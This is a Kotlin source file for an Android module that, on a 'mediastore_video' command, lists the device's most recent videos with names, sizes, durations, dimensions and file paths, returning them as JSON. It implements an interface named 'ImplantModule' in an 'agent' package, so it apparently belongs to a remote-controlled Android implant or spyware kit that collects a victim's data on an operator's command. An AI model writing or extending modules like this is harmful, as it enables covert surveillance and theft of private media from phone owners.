package com.platform.agent.modules

import android.content.Context
import android.os.Build
import android.provider.MediaStore
import org.json.JSONArray
import org.json.JSONObject

object MediaStoreVideoModule : ImplantModule {
    override val commandName = "mediastore_video"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            val limit = params.optInt("limit", 30).coerceIn(1, 150)
            val arr = JSONArray()
            val collection = if (Build.VERSION.SDK_INT >= 29) {
                MediaStore.Video.Media.getContentUri(MediaStore.VOLUME_EXTERNAL)
            } else {
                MediaStore.Video.Media.EXTERNAL_CONTENT_URI
            }
            val projection = arrayOf(
                MediaStore.Video.Media._ID,
                MediaStore.Video.Media.DISPLAY_NAME,
                MediaStore.Video.Media.SIZE,
                MediaStore.Video.Media.DURATION,
                MediaStore.Video.Media.MIME_TYPE,
                MediaStore.Video.Media.WIDTH,
                MediaStore.Video.Media.HEIGHT,
                MediaStore.Video.Media.DATA
            )
            context.contentResolver.query(
                collection, projection, null, null,
                MediaStore.Video.Media.DATE_ADDED + " DESC"
            )?.use { c ->
                var n = 0
                while (c.moveToNext() && n < limit) {
                    fun col(name: String) = c.getColumnIndex(name)
                    arr.put(
                        JSONObject()
                            .put("id", c.getLong(c.getColumnIndexOrThrow(MediaStore.Video.Media._ID)))
                            .put("name", c.getString(c.getColumnIndexOrThrow(MediaStore.Video.Media.DISPLAY_NAME)) ?: "")
                            .put("size", c.getLong(c.getColumnIndexOrThrow(MediaStore.Video.Media.SIZE)))
                            .put("duration_ms", c.getLong(c.getColumnIndexOrThrow(MediaStore.Video.Media.DURATION)))
                            .put("mime", c.getString(c.getColumnIndexOrThrow(MediaStore.Video.Media.MIME_TYPE)) ?: "video/*")
                            .put("width", c.getInt(col(MediaStore.Video.Media.WIDTH).coerceAtLeast(0)).let { if (col(MediaStore.Video.Media.WIDTH) >= 0) c.getInt(col(MediaStore.Video.Media.WIDTH)) else 0 })
                            .put("height", if (col(MediaStore.Video.Media.HEIGHT) >= 0) c.getInt(col(MediaStore.Video.Media.HEIGHT)) else 0)
                            .put("path", if (col(MediaStore.Video.Media.DATA) >= 0) c.getString(col(MediaStore.Video.Media.DATA)) ?: "" else "")
                    )
                    n++
                }
            }
            JSONObject().put("ok", true).put("count", arr.length()).put("videos", arr)
        } catch (ex: SecurityException) {
            JSONObject().put("ok", false).put("error", "permission_denied")
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "mediastore_video_failed")
        }
    }
}
